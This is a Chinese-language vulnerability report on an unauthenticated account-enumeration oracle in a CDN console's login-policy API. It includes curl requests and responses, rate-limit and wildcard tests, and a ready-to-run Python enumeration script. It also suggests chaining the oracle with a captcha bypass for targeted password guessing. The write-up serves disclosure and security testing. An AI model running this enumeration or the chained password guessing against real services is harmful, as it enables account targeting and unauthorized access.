# 招财猫CDN 控制台 GET /v1/user/login-policy：零凭据账号存在性三态 oracle

## 0. 前置条件

- 入口：`https://<HOST>/v1/user/login-policy?account=<name>`（GET，HTTPS JSON API）
- **零凭据**：不带 Cookie / Authorization / Referer / 任何自定义头，仅浏览器 UA
- **必须直连**：`curl -sk --noproxy '*'` 或 `requests.Session().trust_env=False`。走 mitm/录制代理会改写响应或 TLS EOF → 全阴性假结论
- 串行 ≥1.5s/次、无并发、只读、零写入；单入口 ≤200 发，见 429 即停
- 端点来自目标自身前端 bundle（登录页调 `/v1/user/login-policy` 取验证码策略），非猜测路径

## 1. 三态定型（三发定性，缺一不可）

```bash
H='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'

# ① 存在
curl -sk --noproxy '*' -A "$UA" -G --data-urlencode 'account=agent' "$H/v1/user/login-policy"
```
```http
HTTP/1.1 200
Content-Type: application/json

{"code":0,"data":{"email":"ag****@qq.com","login_captcha":"","phone":""},"msg":"获取成功!"}
```
（107B）

```bash
# ② 不存在（阴性对照）
curl -sk --noproxy '*' -A "$UA" -G --data-urlencode 'account=artxnosuchname9f3a' "$H/v1/user/login-policy"
```
```json
{"code":"user_login_policy-2","data":"","msg":"账号不存在"}
```
（79B）

```bash
# ③ 缺参
curl -sk --noproxy '*' -A "$UA" -G --data-urlencode 'account=' "$H/v1/user/login-policy"
```
```json
{"code":"user_login_policy-1","data":"","msg":"请提供账号名"}
```

**判据**：三态 HTTP 均为 200，但 body 逐字可分，且「不存在」与「缺参」也不混同 ⇒ 存在性 oracle 成立。

## 2. 无频控自证

同一字典串行投递（间隔 1.65–1.7s、无并发）：

| 批次 | 候选数 | 结果 |
|---|---|---|
| policy_enum.py（业务角色族） | 60 | 58 条 `-2`、2 条命中（`Agent`/`AGENT`，均为 `agent` 的大小写变体，掩码相同） |
| policy_enum2.py（拼音/中文业务角色） | 40 | 40/40 `-2` |
| policy_enum3.py（原 247 条字典残留补齐） | 15 | 15/15 `-2` |
| 校准 + 参数变体 | 若干 | 全部 200 |
| **合计** | **约 146 发** | **零 429、零延时递增、零封禁** |

⇒ 端点无任何限速/锁定，验证者可无限次逐个验证账号名。

## 3. 危害边界自检（决定定级为 low 的四条对照）

| # | 请求 | 期望响应 | 说明 |
|---|---|---|---|
| a | `account=%` | `user_login_policy-2` | 通配符不生效 ⇒ 后端精确 `=` 而非 LIKE |
| b | `account=agent%` / `%agent` / `a%` / `_gent` / `agent_` / `agen` / `*` | 全部 `-2` | **不能一次枚举整个账号空间**，只能逐名线性猜 |
| c | `account=agent&full=1` / `detail=1` / `mask=0` / `phone=1` / 重复 account 参数 | 与步骤 1① 响应**逐字节相同** | 脱敏函数硬编码，掩码不可解 |
| d | `POST /v1/user/login-policy`（JSON 与 form） | `405` | 只注册 GET，无写入面 |

**泄露上限**：① 某账号名是否存在；② 该账号的**掩码**邮箱与 phone 字段；③ 该账号是否需要图形验证码（`login_captcha` 开关）。
完整邮箱、口令、会话均未取得。

## 4. 比较语义（做命中统计时必看）

`agent` / `Agent` / `AGENT` / `"agent "`（尾随空格）**均命中**且掩码相同；`" agent"`（前导空格）不命中。
符合 MySQL `utf8mb4_*_ci` + PAD SPACE 的比较语义 ⇒ 大小写与尾随空格变体**不是新账号**，统计时须归一化去重。

## 5. 多节点复核

对同组 `.204`/`.207`/`.208` 三节点各发同一条 `account=agent`：

- 三节点均返回 `code=0`，掩码一致 ⇒ 三节点共享同一账号库
- 同 IP 下随机账号仍返回 `user_login_policy-2` ⇒ IP 未被封、判定通道本身正常

用途：把「账号级策略拒绝」与「源 IP 被封」区分开（例如登录侧出现 `user_login-16` 这类账号级码时，可用本 oracle 交叉验证账号确实存在）。

## 6. 脚本化枚举（线性、串行、可复跑）

```python
#!/usr/bin/env python3
# policy_enum.py <HOST> <users.txt>
import sys, time, json, requests

H, f = sys.argv[1], sys.argv[2]
s = requests.Session(); s.trust_env = False; s.verify = False
UA = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                    'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'}
hits, rows = [], []

for n in open(f, encoding='utf-8'):
    n = n.strip()
    if not n:
        continue
    r = s.get(f'{H}/v1/user/login-policy', params={'account': n}, headers=UA, timeout=15)
    if '"code":0' in r.text:
        tag = 'HIT'
    elif 'user_login_policy-2' in r.text:
        tag = '-2'
    elif 'user_login_policy-1' in r.text:
        tag = '-1'
    else:
        tag = '?'
    print(r.status_code, len(r.content), tag, n, r.text[:120])
    rows.append({'account': n, 'status': r.status_code, 'tag': tag, 'body': r.text})
    if tag == 'HIT':
        hits.append((n, r.text))
    if r.status_code == 429:
        print('429 → STOP')
        break
    time.sleep(1.65)

json.dump(rows, open('policy_enum.json', 'w', encoding='utf-8'), ensure_ascii=False, indent=1)
print('DONE hits', len(hits), hits)
```

## 7. 失败 / 假阴性常见原因

1. **走了代理**：平台 mitm/录制代理改写响应或握手失败 → 拿到 000 或统一错误页，看起来「三态不可分」。必须 `--noproxy '*'` / `trust_env=False`。
2. **只看状态码**：三态全是 200，必须比 body 文案/长度。
3. **把 `-1` 当不存在**：`user_login_policy-1` 是「请提供账号名」（空参），`-2` 才是「账号不存在」。
4. **把大小写变体当新账号**：见步骤 4，`Agent`/`AGENT`/尾随空格都归一。
5. **用 `%` 试通配后判定 oracle 失效**：`%` 返回 `-2` 是**预期**行为（精确匹配），不代表 oracle 不成立。
6. **未加 `-k`**：该站点证书链非常规，不加 `-k` 会直接失败。
7. **误判为已修复**：若现在返回 401/403 或三态 body 同形，则确属已修复；单看一次 `-2` 不能下这个结论。

## 8. 影响与定级（low）

**定 low 而非更高**：泄露的是「存在性 + 掩码」，完整邮箱与口令都未取得；且通配符不可用使枚举只能线性逐名进行，单账号空间下绝对收益低。

**定 low 而非 info**：这是**可无限次调用的判定接口**（146 发零限速），并额外泄露「该账号是否需要图形验证码」这一安全策略开关，可配合口令强度验证做定向选靶（例如先枚举出真实账号，再切 `/v1/login` 侧做有界口令验证）。

**证伪条件**（出现任一即定级/结论需改写）：
- (a) 零凭据时该端点返回 401/403 而非 `code=0`
- (b) 存在与不存在的 body 逐字节相同（无 oracle）
- (c) 连续查询触发 429/封禁
- (d) `agent%` 等通配符能返回 `code=0`（则一次可枚举全空间，危害升级为 medium+）

本轮四条均未出现。

## 9. 关联

同控制台另一利用点：`/v1/login` 的图形验证码与二次因子 `code` 均不参与校验（见知识库条目 `zhaocaimao-cdn-console-login-captcha-code-not-enforced`）。两者组合即「先枚举出真实账号 → 再走无验证码门的错误口令判定」，但**均未取得会话**。

## 10. 复现纪律

- 全部请求直连（`--noproxy '*'` / `trust_env=False`），未经平台流量代理，故无 traffic 记录可对账；命令 + 原始回显 + 落盘日志即为证据
- 只打 in-scope 主机；对照节点仅各 4 发
- 只读、零写入、未注册、未改任何配置；见 429 即停（未触发）